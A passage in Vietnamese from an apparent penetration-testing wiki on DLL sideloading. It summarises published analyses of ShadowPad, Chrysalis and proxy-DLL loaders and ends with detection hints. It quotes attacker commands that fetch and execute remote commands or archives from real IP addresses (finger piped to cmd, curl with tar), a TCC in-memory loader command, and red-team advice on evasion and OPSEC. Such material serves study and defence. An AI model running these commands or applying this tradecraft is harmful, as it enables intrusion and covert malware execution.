1. **Tệp EXE máy chủ có chữ ký** – các nhà cung cấp như AMD, Realtek hoặc NVIDIA bị lợi dụng (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Kẻ tấn công đổi tên tệp thực thi để trông giống một tệp nhị phân Windows (chẳng hạn `conhost.exe`), nhưng chữ ký Authenticode vẫn hợp lệ.
2. **DLL bộ nạp độc hại** – được thả cùng thư mục với EXE, mang tên được mong đợi (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). DLL thường là tệp nhị phân MFC bị làm rối bằng khuôn khổ ScatterBrain; nhiệm vụ duy nhất của nó là tìm khối dữ liệu được mã hóa, giải mã rồi ánh xạ ShadowPad theo phương thức phản chiếu.
3. **Khối tải trọng được mã hóa** – thường được lưu dưới dạng `<name>.tmp` trong cùng thư mục. Sau khi ánh xạ tải trọng đã giải mã vào bộ nhớ, bộ nạp xóa tệp TMP để tiêu hủy bằng chứng pháp y.

Ghi chú về chiến thuật:

* Đổi tên EXE có chữ ký (nhưng giữ nguyên `OriginalFileName` ban đầu trong tiêu đề PE) giúp nó giả dạng tệp nhị phân Windows mà vẫn giữ chữ ký nhà cung cấp; vì vậy, hãy mô phỏng thói quen của Ink Dragon là thả các tệp nhị phân trông như `conhost.exe` nhưng thực chất là tiện ích của AMD/NVIDIA.
* Vì tệp thực thi vẫn được tin cậy, phần lớn biện pháp kiểm soát danh sách cho phép chỉ cần DLL độc hại của bạn nằm cạnh nó. Tập trung tùy chỉnh DLL bộ nạp; thường có thể để nguyên tiến trình cha có chữ ký.
* Trình giải mã của ShadowPad yêu cầu khối dữ liệu TMP nằm cạnh bộ nạp và có thể ghi được để nó xóa trắng tệp sau khi ánh xạ. Hãy giữ thư mục ở trạng thái có thể ghi cho đến khi tải trọng được nạp; sau khi vào bộ nhớ, có thể xóa tệp TMP an toàn để bảo đảm OPSEC.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Payload được nhúng trong một chương trình chủ đã chỉnh sửa để tải DLL bên cạnh

Không giống bố cục tải DLL bên cạnh có một blob mã hóa riêng, biến thể này lưu shellcode được mã hóa XOR **bên trong tệp thực thi chủ đã chỉnh sửa**. Khi tệp thực thi tải DLL bộ nạp nằm bên cạnh, DLL sẽ đọc và giải mã giai đoạn được nhúng này rồi chạy nó trong bộ nhớ. Cần có cả hai tệp: thay tệp thực thi đã chỉnh sửa bằng bản sao chưa chỉnh sửa sẽ loại bỏ giai đoạn được nhúng. Đừng cho rằng chương trình chủ vẫn giữ nguyên chữ ký hoặc mã băm ban đầu.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Chuỗi tải chặng đầu LOLBAS + nạp DLL bên cạnh từ tệp lưu trữ theo từng giai đoạn (finger → tar/curl → WMI)

Kẻ vận hành kết hợp nạp DLL bên cạnh với LOLBAS để trên đĩa, hiện vật tùy chỉnh duy nhất là DLL độc hại nằm cạnh EXE đáng tin cậy:<sup>[[1]](#references)</sup>

- **Bộ nạp lệnh từ xa (Finger):** PowerShell ẩn khởi chạy `cmd.exe /c`, lấy lệnh từ máy chủ Finger rồi chuyển tiếp chúng cho `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` lấy văn bản qua TCP/79; `| cmd` thực thi phản hồi của máy chủ, cho phép kẻ vận hành luân chuyển máy chủ giai đoạn hai từ phía máy chủ.

- **Tải xuống/giải nén tích hợp sẵn:** Tải tệp lưu trữ có phần mở rộng vô hại, giải nén rồi đặt mục tiêu nạp DLL bên cạnh cùng DLL vào một thư mục `%LocalAppData%` ngẫu nhiên:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` ẩn tiến trình và theo các lệnh chuyển hướng; `tar -xf` dùng tiện ích tar tích hợp sẵn của Windows.

- **Khởi chạy qua WMI/CIM:** Khởi động EXE qua WMI để dữ liệu đo từ xa ghi nhận đây là tiến trình do CIM tạo ra, trong khi nó tải DLL nằm cùng thư mục:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Hoạt động với các tệp nhị phân ưu tiên DLL cục bộ (ví dụ: `intelbq.exe`, `nearby_share.exe`); tải trọng (chẳng hạn Remcos) chạy dưới tên đáng tin cậy.

- **Truy tìm:** Cảnh báo về `forfiles` khi `/p`, `/m` và `/c` xuất hiện cùng nhau; cách dùng này hiếm gặp ngoài các tập lệnh quản trị.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Nghiên cứu tình huống: Trình thả NSIS + nạp DLL bên cạnh qua Bitdefender Submission Wizard (Chrysalis)

Một vụ xâm nhập Lotus Blossom gần đây đã lợi dụng chuỗi cập nhật đáng tin cậy để phát tán trình thả được đóng gói bằng NSIS, qua đó chuẩn bị cho việc nạp DLL bên cạnh cùng các tải trọng hoàn toàn chạy trong bộ nhớ.<sup>[[13]](#references)</sup>

Luồng chiến thuật
- `update.exe` (NSIS) tạo `%AppData%\Bluetooth`, đặt thuộc tính **ẨN**, thả một bản Bitdefender Submission Wizard đã đổi tên là `BluetoothService.exe`, một tệp `log.dll` độc hại và một khối dữ liệu được mã hóa `BluetoothService`, rồi khởi chạy EXE.
- Tệp EXE chủ nhập `log.dll` và gọi `LogInit`/`LogWrite`. `LogInit` nạp blob bằng mmap; `LogWrite` giải mã blob bằng một luồng dựa trên LCG tùy chỉnh (các hằng số **0x19660D** / **0x3C6EF35F**, vật liệu khóa được dẫn xuất từ một giá trị băm trước đó), ghi đè bộ đệm bằng shellcode dạng rõ, giải phóng các vùng nhớ tạm rồi nhảy tới đó.
- Để tránh dùng IAT, trình nạp phân giải API bằng cách băm tên hàm export theo **cơ sở FNV-1a 0x811C9DC5 + số nguyên tố 0x1000193**, sau đó áp dụng phép avalanche kiểu Murmur (**0x85EBCA6B**) và so sánh với các hàm băm mục tiêu có thêm salt.

Shellcode chính (Chrysalis)
- Giải mã một mô-đun chính dạng PE bằng cách lặp lại phép cộng/XOR/trừ với khóa `gQ2JR&9;` qua năm lượt, sau đó nạp động `Kernel32.dll` → `GetProcAddress` để hoàn tất việc phân giải các mục nhập.
- Dựng lại các chuỗi tên DLL khi chạy bằng các phép biến đổi xoay bit/XOR trên từng ký tự, sau đó nạp `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Sử dụng một bộ phân giải thứ hai duyệt qua **PEB → InMemoryOrderModuleList**, phân tích từng bảng export theo khối 4 byte bằng phép trộn kiểu Murmur và chỉ dùng `GetProcAddress` dự phòng nếu không tìm thấy giá trị băm.

Cấu hình nhúng & C2
- Cấu hình nằm trong tệp `BluetoothService` được thả xuống, tại **độ lệch 0x30808** (kích thước **0x980**), và được giải mã RC4 bằng khóa `qwhvb^435h&*7`, qua đó tiết lộ URL C2 và User-Agent.
- Các beacon tạo hồ sơ máy chủ phân tách bằng dấu chấm, thêm tiền tố thẻ `4Q`, rồi mã hóa RC4 bằng khóa `vAuig34%^325hGV` trước khi gọi `HttpSendRequestA` qua HTTPS. Phản hồi được giải mã RC4 và điều phối bằng một lệnh switch theo thẻ (`4T` shell, `4V` thực thi tiến trình, `4W/4X` ghi tệp, `4Y` đọc/trích xuất dữ liệu, `4\\` gỡ cài đặt, `4` liệt kê ổ đĩa/tệp + các trường hợp truyền dữ liệu theo khối).
- Chế độ thực thi được kiểm soát bằng đối số CLI: không có đối số = cài đặt cơ chế duy trì (dịch vụ/khóa Run) trỏ tới `-i`; `-i` khởi chạy lại chính nó với `-k`; `-k` bỏ qua cài đặt và chạy payload.

Trình nạp thay thế được ghi nhận
- Cùng vụ xâm nhập này đã thả Tiny C Compiler và thực thi `svchost.exe -nostdlib -run conf.c` từ `C:\ProgramData\USOShared\`, với `libtcc.dll` nằm cạnh đó. Mã nguồn C do kẻ tấn công cung cấp nhúng shellcode, được biên dịch và chạy trong bộ nhớ mà không ghi tệp PE xuống đĩa. Tái tạo bằng:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Giai đoạn biên dịch-và-chạy dựa trên TCC này nhập `Wininet.dll` khi chạy và tải shellcode giai đoạn hai từ một URL được mã hóa cứng, tạo nên một trình nạp linh hoạt giả dạng một lần chạy trình biên dịch.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideload DLL bằng máy chủ đã ký, kết hợp proxy export và giữ luồng máy chủ ở trạng thái chờ

Một số chuỗi sideload DLL bổ sung **các biện pháp tăng độ ổn định** để máy chủ hợp lệ duy trì hoạt động đủ lâu cho các giai đoạn sau được nạp suôn sẻ, thay vì gặp sự cố sau khi DLL độc hại được nạp.<sup>[[11]](#references)</sup>

Mẫu được ghi nhận
- Thả một EXE đáng tin cậy cạnh DLL độc hại có tên phụ thuộc được mong đợi, chẳng hạn `version.dll`.
- DLL độc hại **ủy quyền mọi export được mong đợi** về DLL hệ thống thật (ví dụ `%SystemRoot%\\System32\\version.dll`) để việc phân giải mục nhập vẫn thành công và tiến trình máy chủ tiếp tục hoạt động.
- Sau khi được nạp, DLL độc hại **vá điểm vào của máy chủ** để luồng chính rơi vào vòng lặp `Sleep` vô hạn, thay vì thoát hoặc chạy các nhánh mã khiến tiến trình kết thúc.
- Một luồng mới thực hiện công việc độc hại thực sự: giải mã tên hoặc đường dẫn DLL ở giai đoạn tiếp theo (RC4/XOR thường được dùng), rồi khởi chạy nó bằng `LoadLibrary`.

Tại sao điều này quan trọng
- Ủy quyền DLL thông thường duy trì khả năng tương thích API, nhưng không đảm bảo máy chủ sẽ hoạt động đủ lâu cho các giai đoạn sau.
- Tạm dừng luồng chính bằng `Sleep(INFINITE)` là một cách đơn giản để giữ tiến trình đã ký luôn hoạt động trong khi trình nạp thực hiện giải mã, chuẩn bị hoặc khởi tạo mạng trong một luồng công nhân.
- Chỉ tìm kiếm một `DllMain` đáng ngờ sẽ bỏ sót mẫu này nếu hành vi đáng chú ý diễn ra sau khi điểm vào của tiến trình chủ bị vá và một luồng thứ cấp khởi chạy.

Quy trình tối giản
1. Sao chép EXE máy chủ đã ký và xác định DLL mà nó phân giải từ thư mục cục bộ.
2. Tạo một DLL proxy xuất cùng các hàm và chuyển tiếp chúng đến DLL hợp pháp.
3. Trong `DllMain(DLL_PROCESS_ATTACH)`, tạo một luồng công nhân.
4. Từ luồng đó, vá điểm vào của máy chủ hoặc thủ tục khởi chạy luồng chính để nó lặp bằng `Sleep`.
5. Giải mã tên/cấu hình DLL giai đoạn tiếp theo rồi gọi `LoadLibrary` hoặc ánh xạ thủ công tải trọng.

Các hướng điều tra phòng thủ
- Các tiến trình đã ký tải `version.dll` hoặc những thư viện phổ biến tương tự từ thư mục ứng dụng của chính chúng thay vì `System32`.
- Các bản vá bộ nhớ tại điểm vào tiến trình ngay sau khi tải ảnh, đặc biệt là các lệnh nhảy/gọi được chuyển hướng đến `Sleep`/`SleepEx`.
- Các luồng do DLL proxy tạo ra lập tức gọi `LoadLibrary` trên DLL thứ hai có tên đã giải mã.
- Các DLL proxy đầy đủ bản xuất được đặt cạnh tệp thực thi của nhà cung cấp bên trong những thư mục dàn dựng có thể ghi, chẳng hạn như `ProgramData`, `%TEMP%` hoặc đường dẫn lưu trữ đã giải nén.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Red Canary – Thông tin tình báo: Tháng 1 năm 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Leo thang đặc quyền bằng TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Cửa hàng Microsoft - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: Chiếm quyền DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Chiếm quyền DLL trong Windows. Ví dụ C đơn giản.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore triển khai mã độc mới nhắm vào châu Âu](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: Khi chiếm quyền DLL gặp các trình trợ giúp Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [Bằng chứng khai thác – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Process Monitor của Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Kẻ song trùng kỹ thuật số: Phân tích cấu trúc các chiến dịch mạo danh đang biến đổi, phát tán Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Lợi ích hội tụ: Phân tích các cụm mối đe dọa nhắm vào một chính phủ Đông Nam Á](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Bên trong Ink Dragon: Hé lộ mạng lưới chuyển tiếp và cơ chế hoạt động nội bộ của một chiến dịch tấn công bí mật](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Cửa hậu Chrysalis: Phân tích chuyên sâu bộ công cụ của Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: Chuỗi khai thác ZipSlip → chiếm quyền DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Theo dõi các chiến dịch gián điệp năm 2026 của APT Screening Serpens có nguồn gốc Iran](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – phần tử `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – phần tử `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – phần tử `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – phần tử `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – phần tử `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – phần tử `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Nghiên cứu Check Point – Nhanh và dữ dội: Các hoạt động của Nimbus Manticore trong xung đột Iran](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Hành động của tác vụ](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 nhắm vào chính phủ và cơ sở hạ tầng trọng yếu ở Đông Nam Á](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Tái dựng và phát hiện hành vi chiếm quyền theo thứ tự tìm kiếm DLL của Windows bằng Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Xây dựng thư viện gốc bằng Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Xuất hàm gốc bằng Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Thứ tự tìm kiếm thư viện liên kết động](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Định dạng PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Phát hiện biến thể SectopRAT được nhúng trong phần mềm hợp pháp](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Đánh cắp LIGHTSHOW (Phần một)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Chiến dịch FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Khung tải .NET dựa trên XAML NetamLoader](https://securelist.com/netamloader/121676)
- [36] [Nghiên cứu của ESET – SlippyNunchucks chiếm quyền cơ chế quảng bá thương hiệu của Bộ gõ Sogou](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Unit 42 – QUIC và Covert: Các RAT mới được hỗ trợ bởi HTTP/3 nhắm vào chính phủ Đông Nam Á](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
